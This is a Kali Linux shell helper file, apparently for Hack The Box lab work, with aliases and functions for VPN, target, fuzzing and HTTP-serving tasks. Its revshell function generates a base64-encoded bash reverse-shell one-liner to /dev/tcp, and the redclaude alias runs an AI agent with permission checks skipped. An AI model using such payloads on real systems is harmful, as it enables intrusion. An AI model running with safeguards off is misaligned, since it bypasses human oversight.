# kali-clean shell helpers, sourced by both ~/.zshrc and Bash (Flyline init),
# so a plain terminal and a tmux pane offer the same aliases and functions.
# Keep it portable between Bash and zsh: no ${x,,}, no read -a, no 0-based
# array indexing. Bash-only completions sit at the end behind BASH_VERSION.

# ---------------------------------------------------------------- PATH
__kc_path_prepend() {
    [[ -d "$1" ]] || return 0
    PATH=":${PATH}:"
    PATH="${PATH//:$1:/:}"
    PATH="${PATH#:}"
    PATH="${PATH%:}"
    PATH="$1${PATH:+:$PATH}"
}
__kc_path_prepend "$HOME/.dotnet/tools"
__kc_path_prepend "$HOME/.pdtm/go/bin"
__kc_path_prepend "$HOME/.npm-global/bin"
__kc_path_prepend "${KREW_ROOT:-$HOME/.krew}/bin"
__kc_path_prepend /home/linuxbrew/.linuxbrew/sbin
__kc_path_prepend /home/linuxbrew/.linuxbrew/bin
unset -f __kc_path_prepend
# pipx/uv/go/cargo dirs go first, same as in tooling.sh.
[[ -r "$HOME/.config/kali-clean/tooling-env.sh" ]] && . "$HOME/.config/kali-clean/tooling-env.sh"
export PATH

export DOTNET_CLI_TELEMETRY_OPTOUT=1
export DOTNET_NOLOGO=1
export DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export WINEDEBUG=-all
export HTB_TARGET_FILE="$HOME/.htb_target"
export WL_DNS="/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt"
export WL_DIR="/usr/share/wordlists/seclists/Discovery/Web-Content/raft-large-directories.txt"

__kc_has() { command -v "$1" >/dev/null 2>&1; }

# ---------------------------------------------------------------- tools
if __kc_has zoxide; then
    if [[ -n ${ZSH_VERSION:-} ]]; then eval "$(zoxide init zsh)"; else eval "$(zoxide init bash)"; fi
fi
if __kc_has eza; then
    alias ls='eza --icons --group-directories-first'
    alias ll='eza -lah --icons --group-directories-first'
fi
# Debian ships bat as batcat.
if __kc_has bat; then
    alias bat='bat --paging=never'
elif __kc_has batcat; then
    alias bat='batcat --paging=never'
fi
if __kc_has nvim; then
    alias vim='nvim'
elif __kc_has vi; then
    alias vim='vi'
fi
if __kc_has xxd; then alias hex='xxd'; else alias hex='od -Ax -tx1z -v'; fi

export NVM_DIR="$HOME/.config/nvm"
__kc_load_nvm() {
    unset -f node npm npx nvm __kc_load_nvm
    [[ -s "$NVM_DIR/nvm.sh" ]] && . "$NVM_DIR/nvm.sh"
    [[ -n ${BASH_VERSION:-} && -s "$NVM_DIR/bash_completion" ]] && . "$NVM_DIR/bash_completion"
}
if [[ -s "$NVM_DIR/nvm.sh" ]]; then
    nvm()  { __kc_load_nvm; nvm "$@"; }
    node() { __kc_load_nvm; node "$@"; }
    npm()  { __kc_load_nvm; npm "$@"; }
    npx()  { __kc_load_nvm; npx "$@"; }
fi

ntlmrelayx.py() {
    /usr/bin/python3 -c \
        'import os, sys; os.set_blocking(sys.stdin.fileno(), True); os.execv(sys.argv[1], sys.argv[1:])' \
        "$HOME/.local/share/pipx/venvs/impacket/bin/ntlmrelayx.py" "$@"
}

# ---------------------------------------------------------------- network
# First IPv4 address of an interface, empty when it has none.
ifip() {
    ip -4 -o addr show "${1:?usage: ifip INTERFACE}" 2>/dev/null \
        | awk '$3 == "inet" {sub(/\/.*/, "", $4); print $4; exit}'
}
# tun0 address (VPN), falling back to the primary LAN address.
myip() {
    local addr
    addr=$(ifip tun0)
    [[ -n $addr ]] || addr=$(hostname -I 2>/dev/null | awk '{print $1}')
    printf '%s\n' "$addr"
}
mytun0() {
    local addr
    addr=$(ifip tun0)
    [[ -n $addr ]] || { printf 'mytun0: tun0 has no IPv4 address (VPN down?)\n' >&2; return 1; }
    printf '%s\n' "$addr"
}
alias tunip='mytun0'
alias mylan='hostname -I | awk "{print \$1}"'
alias vpnstat='ip a show tun0 2>/dev/null && printf "\n" && pgrep -a openvpn'

# HTTP server on PORT (default 8000) serving DIR (default .), with the URL to use.
server() {
    local port=${1:-8000} dir=${2:-.}
    [[ $port =~ ^[0-9]+$ ]] && (( port > 0 && port < 65536 )) || {
        printf 'usage: server [PORT] [DIR]\n' >&2
        return 2
    }
    printf '[+] http://%s:%s/ serving %s\n' "$(myip)" "$port" "$dir"
    python3 -m http.server "$port" --directory "$dir"
}
alias serve='server'
alias http='python3 -m http.server'
if __kc_has uploadserver; then
    alias serveup='uploadserver 8000'
else
    alias serveup='python3 -m uploadserver 8000'
fi
[[ -d /opt/payloads ]] && alias servepl='server 8000 /opt/payloads'

alias listen='nc -lvnp'
revshell() {
    local port=${1:-4444}
    printf 'bash -i >& /dev/tcp/%s/%s 0>&1\n' "$(myip)" "$port" | base64 -w0
    printf '\n'
}
alias subs='subfinder -all -silent'
if __kc_has httpx-pd; then
    alias httpx='httpx-pd'
    alias probe='httpx-pd -silent -title -tech-detect -status-code'
elif __kc_has httpx-toolkit; then
    alias probe='httpx-toolkit -silent -title -tech-detect -status-code'
else
    alias probe='httpx -silent -title -tech-detect -status-code'
fi
alias pen='penelope'
alias pen4444='penelope 4444 -i tun0'
alias pen9001='penelope 9001 -i tun0'
alias kymera='fping -a -g'
alias oscan='sudo nmap -sC -sV --min-rate 5000 -p- -vv -oA nmap/fullscan'
alias ports='ss -tulpn'
alias ip4='ip -4 addr show'
alias ping='ping -c 5'

[[ -d /opt/tools/gtfobins/_gtfobins ]] && alias gtfo='cd /opt/tools/gtfobins/_gtfobins && ls'
[[ -d /opt/tools/lolbas/yml/OSBinaries ]] && alias lolbas='cd /opt/tools/lolbas/yml/OSBinaries && ls'
[[ -d /opt/tools/PayloadsAllTheThings ]] && alias payloads='cd /opt/tools/PayloadsAllTheThings && ls'
[[ -x $HOME/LABS/HTB/Evasion/revgen.py ]] && alias revgen="$HOME/LABS/HTB/Evasion/revgen.py"
alias winr='WINEDEBUG=-all wine'
alias redclaude='claude --allow-dangerously-skip-permissions'

# ---------------------------------------------------------------- general
__kc_clear_all() { clear; printf '\e[3J'; [[ -n ${TMUX:-} ]] && tmux clear-history; return 0; }
alias cls='__kc_clear_all'
alias c='__kc_clear_all'
alias bashrc='vim ~/.bashrc'
alias zshrc='vim ~/.zshrc'
alias vimrc='vim ~/.vimrc'
alias tmuxrc='vim ~/.tmux.conf'
alias shellrc='vim ~/.config/shell/common.sh'
if [[ -n ${ZSH_VERSION:-} ]]; then alias reload='source ~/.zshrc'; else alias reload='source ~/.bashrc'; fi
alias ..='cd ..'
alias ...='cd ../..'
alias ....='cd ../../..'
alias .....='cd ../../../..'
alias -- -='cd -'
alias rm='rm -i'
alias cp='cp -i'
alias mv='mv -i'
alias h='history'
alias hg='history | grep'
alias psg='ps aux | grep -v grep | grep'
alias which-command='type -a'
alias df='df -h'
alias du='du -h'
alias free='free -h'
alias gs='git status'
alias gc='git commit -m'
alias gp='git push'
alias gl='git log --oneline --graph --decorate -20'
alias d='docker'
alias dc='docker compose'
alias dps='docker ps'
alias dpsa='docker ps -a'
alias pkgadd='sudo apt install'
alias pkgsearch='apt search'
alias sysupdate='sudo apt update && sudo apt full-upgrade'

mkcd() {
    [[ $# -eq 1 ]] || { printf 'usage: mkcd DIRECTORY\n' >&2; return 2; }
    mkdir -p -- "$1" && cd -- "$1"
}

extract() {
    [[ $# -eq 1 ]] || { printf 'usage: extract ARCHIVE\n' >&2; return 2; }
    [[ -f $1 ]] || { printf 'extract: file not found: %s\n' "$1" >&2; return 1; }
    case $1 in
        *.tar.bz2|*.tbz2) tar --extract --bzip2 --file="$1" ;;
        *.tar.gz|*.tgz)   tar --extract --gzip --file="$1" ;;
        *.tar.xz)         tar --extract --xz --file="$1" ;;
        *.tar)            tar --extract --file="$1" ;;
        *.bz2)            bunzip2 -- "$1" ;;
        *.rar)            unrar x -- "$1" ;;
        *.gz)             gunzip -- "$1" ;;
        *.zip)            unzip -- "$1" ;;
        *.Z)              uncompress -- "$1" ;;
        *.7z)             7z x -- "$1" ;;
        *) printf 'extract: unsupported format: %s\n' "$1" >&2; return 2 ;;
    esac
}

# ---------------------------------------------------------------- vpn
vpn() {
    local vpn_dir="$HOME/VPN/HTB" vpn_file= candidate base ip want i
    if [[ $# -eq 0 ]]; then
        printf 'Available VPN profiles in %s:\n' "$vpn_dir"
        find "$vpn_dir" -maxdepth 1 -name '*.ovpn' -printf '  - %f\n' 2>/dev/null | sed 's/\.ovpn$//' 
        printf '\nUsage: vpn PROFILE\n       vpn -k\n'
        return 0
    fi
    [[ $# -eq 1 ]] || { printf 'usage: vpn PROFILE|-k|kill\n' >&2; return 2; }

    if [[ $1 == -k || $1 == kill ]]; then
        printf '[+] Stopping active OpenVPN processes...\n'
        sudo pkill -INT -x openvpn 2>/dev/null || true
        sleep 1
        pgrep -x openvpn >/dev/null && sudo pkill -KILL -x openvpn
        printf '[+] VPN stopped.\n'
        return 0
    fi

    if [[ -f "$vpn_dir/$1.ovpn" ]]; then
        vpn_file="$vpn_dir/$1.ovpn"
    elif [[ -f "$vpn_dir/$1" ]]; then
        vpn_file="$vpn_dir/$1"
    else
        want=$(printf '%s' "$1" | tr '[:upper:]' '[:lower:]')
        vpn_file=$(find "$vpn_dir" -maxdepth 1 -name '*.ovpn' 2>/dev/null \
            | while IFS= read -r candidate; do
                base=$(printf '%s' "${candidate##*/}" | tr '[:upper:]' '[:lower:]')
                [[ $base == *"$want"* ]] && { printf '%s\n' "$candidate"; break; }
            done)
    fi
    [[ -f $vpn_file ]] || { printf 'vpn: profile not found: %s\n' "$1" >&2; return 1; }

    if pgrep -x openvpn >/dev/null; then
        printf '[i] Stopping the current VPN first...\n'
        sudo pkill -INT -x openvpn
        sleep 2
    fi

    base=${vpn_file##*/}
    printf '[+] Connecting with %s...\n' "$base"
    sudo openvpn --config "$vpn_file" --daemon --log "/tmp/vpn-${base%.ovpn}.log"

    printf '[.] Waiting for tun0'
    for ((i = 0; i < 15; i++)); do
        ip=$(ifip tun0)
        if [[ -n $ip ]]; then
            printf '\n[+] Connected. tun0: %s\n' "$ip"
            return 0
        fi
        printf '.'
        sleep 1
    done
    printf '\nvpn: timed out; inspect /tmp/vpn-%s.log\n' "${base%.ovpn}" >&2
    return 1
}

# ---------------------------------------------------------------- target
__kc_valid_ipv4() {
    printf '%s' "$1" | awk -F. 'NF != 4 {exit 1}
        {for (i = 1; i <= 4; i++) if ($i !~ /^[0-9][0-9]?[0-9]?$/ || $i + 0 > 255) exit 1}'
}
__kc_valid_hostname() {
    [[ $1 =~ ^([A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?\.)*[A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?$ ]]
}

__kc_load_target() {
    [[ -r $HTB_TARGET_FILE ]] || return 0
    local key value
    while IFS='=' read -r key value; do
        key=${key#export }
        value=${value#\"}
        value=${value%\"}
        case $key in
            IP)    __kc_valid_ipv4 "$value" && export IP=$value ;;
            RHOST) __kc_valid_hostname "$value" && export RHOST=$value ;;
        esac
    done < "$HTB_TARGET_FILE"
    return 0
}
__kc_load_target

tgt() {
    local target_tmp escaped_host
    if [[ ${1:-} == -c || ${1:-} == clear ]]; then
        unset IP RHOST
        command rm -f -- "$HTB_TARGET_FILE"
        printf '[+] Target cleared.\n'
        return 0
    fi
    if [[ $# -eq 0 ]]; then
        if [[ -n ${IP:-} ]]; then
            printf '[i] Target: IP=%s HOST=%s\n' "$IP" "${RHOST:-<none>}"
        else
            printf 'tgt: no target; usage: tgt IP [HOSTNAME]\n' >&2
        fi
        return 0
    fi
    (( $# <= 2 )) || { printf 'usage: tgt IP [HOSTNAME]\n' >&2; return 2; }
    __kc_valid_ipv4 "$1" || { printf 'tgt: invalid IPv4 address: %s\n' "$1" >&2; return 2; }
    if [[ -n ${2:-} ]] && ! __kc_valid_hostname "$2"; then
        printf 'tgt: invalid hostname: %s\n' "$2" >&2
        return 2
    fi

    export IP=$1
    if [[ -n ${2:-} ]]; then
        export RHOST=$2
        escaped_host=${RHOST//./\\.}
        sudo sed -i "/[[:space:]]${escaped_host}$/d" /etc/hosts
        printf '%s %s\n' "$IP" "$RHOST" | sudo tee -a /etc/hosts >/dev/null
        printf '[+] /etc/hosts: %s %s\n' "$IP" "$RHOST"
    else
        unset RHOST
    fi

    target_tmp=$(mktemp "${HTB_TARGET_FILE}.XXXXXX") || return 1
    chmod 0600 "$target_tmp"
    printf 'IP=%s\n' "$IP" > "$target_tmp"
    [[ -n ${RHOST:-} ]] && printf 'RHOST=%s\n' "$RHOST" >> "$target_tmp"
    command mv -f -- "$target_tmp" "$HTB_TARGET_FILE"
    printf '[+] Target: IP=%s HOST=%s\n' "$IP" "${RHOST:-<none>}"
}

vhost() {
    [[ $# -ge 1 && $# -le 2 ]] || { printf 'usage: vhost DOMAIN [WORDLIST]\n' >&2; return 2; }
    [[ -n ${IP:-} ]] || { printf 'vhost: set a target first with: tgt IP [HOSTNAME]\n' >&2; return 1; }
    local domain=$1 wordlist=${2:-$WL_DNS}
    [[ -r $wordlist ]] || { printf 'vhost: wordlist not readable: %s\n' "$wordlist" >&2; return 1; }
    ffuf -w "$wordlist" -H "Host: FUZZ.$domain" -u "http://$IP" -c -ac
}

fdir() {
    [[ $# -ge 1 ]] || { printf 'usage: fdir URL [WORDLIST] [FFUF_ARGS...]\n' >&2; return 2; }
    local url=$1 wordlist=$WL_DIR
    shift
    [[ $url == *FUZZ* ]] || url="${url%/}/FUZZ"
    if [[ -n ${1:-} && -f $1 ]]; then
        wordlist=$1
        shift
    fi
    [[ -r $wordlist ]] || { printf 'fdir: wordlist not readable: %s\n' "$wordlist" >&2; return 1; }
    ffuf -w "$wordlist" -u "$url" -c "$@"
}

unset -f __kc_has

# ---------------------------------------------------------------- cwd
# Remember the cwd so mod+Return opens the next terminal here (zsh does this in .zshrc).
if [[ -n ${BASH_VERSION:-} ]]; then
    __kc_track_pwd() { printf '%s\n' "$PWD" > ~/.cache/i3/last_pwd 2>/dev/null; return 0; }
    [[ " ${PROMPT_COMMAND[*]} " == *" __kc_track_pwd "* ]] || PROMPT_COMMAND+=(__kc_track_pwd)
fi

# ---------------------------------------------------------------- completion
__kc_vpn_profiles() {
    find "$HOME/VPN/HTB" -maxdepth 1 -name '*.ovpn' -printf '%f\n' 2>/dev/null | sed 's/\.ovpn$//'
}
if [[ -n ${BASH_VERSION:-} ]]; then
    _vpn_complete() { COMPREPLY=( $(compgen -W "-k kill $(__kc_vpn_profiles)" -- "${COMP_WORDS[COMP_CWORD]}") ); }
    _tgt_complete() {
        COMPREPLY=()
        (( COMP_CWORD == 1 )) && COMPREPLY=( $(compgen -W '-c clear' -- "${COMP_WORDS[COMP_CWORD]}") )
    }
    complete -F _vpn_complete vpn
    complete -F _tgt_complete tgt
    complete -f extract
    complete -f fdir
elif [[ -n ${ZSH_VERSION:-} ]] && (( $+functions[compdef] )); then
    _kc_vpn() {
        compadd -- -k kill $(__kc_vpn_profiles)
    }
    _kc_tgt() { (( CURRENT == 2 )) && compadd -- -c clear; }
    compdef _kc_vpn vpn
    compdef _kc_tgt tgt
    compdef _files extract fdir
fi
